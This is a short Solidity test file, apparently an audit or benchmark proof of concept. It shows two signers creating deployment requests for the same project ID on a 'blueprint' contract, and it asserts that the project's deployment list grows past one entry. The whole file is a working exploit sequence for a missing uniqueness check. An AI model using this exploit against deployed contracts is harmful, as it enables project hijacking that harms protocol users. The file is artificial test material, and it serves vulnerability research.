// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9019_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 pk1 = 0xA11CE;
        address signer1 = vm.addr(pk1);
        uint256 pk2 = 0xB0B;
        address signer2 = vm.addr(pk2);
        _attacker(signer1);
        _attacker(signer2);

        bytes32 pid = keccak256("targetProject");
        string memory proposal = "proposal";
        string memory url = "https://example.com";

        // First signer creates the project and deployment request
        bytes32 digest1 = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v1, bytes32 r1, bytes32 s1) = vm.sign(pk1, digest1);
        bytes memory sig1 = abi.encodePacked(r1, s1, v1);
        vm.prank(signer1);
        blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url, sig1);

        // Second signer tries the same projectId via the signature path
        bytes32 digest2 = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v2, bytes32 r2, bytes32 s2) = vm.sign(pk2, digest2);
        bytes memory sig2 = abi.encodePacked(r2, s2, v2);
        vm.prank(signer2);
        blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url, sig2);

        // Harmful outcome: deploymentIdList for the project should have grown
        (, , bytes32[] memory list) = blueprint.getProjectInfo(pid);
        assertGt(list.length, 1, "deploymentIdList did not grow");
    }
}
